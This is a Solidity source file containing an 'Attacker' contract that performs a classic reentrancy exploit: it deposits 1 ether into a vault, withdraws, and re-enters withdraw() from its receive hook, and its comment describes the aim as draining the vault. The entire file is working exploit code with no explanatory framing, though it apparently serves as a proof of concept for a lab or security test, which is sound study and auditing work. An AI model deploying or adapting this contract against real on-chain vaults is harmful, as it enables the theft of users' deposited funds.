// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// Reenters withdraw() from the receive hook to drain the vault.
contract Attacker {
    IVault public vault;

    constructor(IVault v) {
        vault = v;
    }

    uint256 constant SEED = 1 ether;

    /// Uses the attacker's own funded balance (no value routed via the script).
    function attack() external {
        vault.deposit{value: SEED}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) {
            vault.withdraw();
        }
    }
}
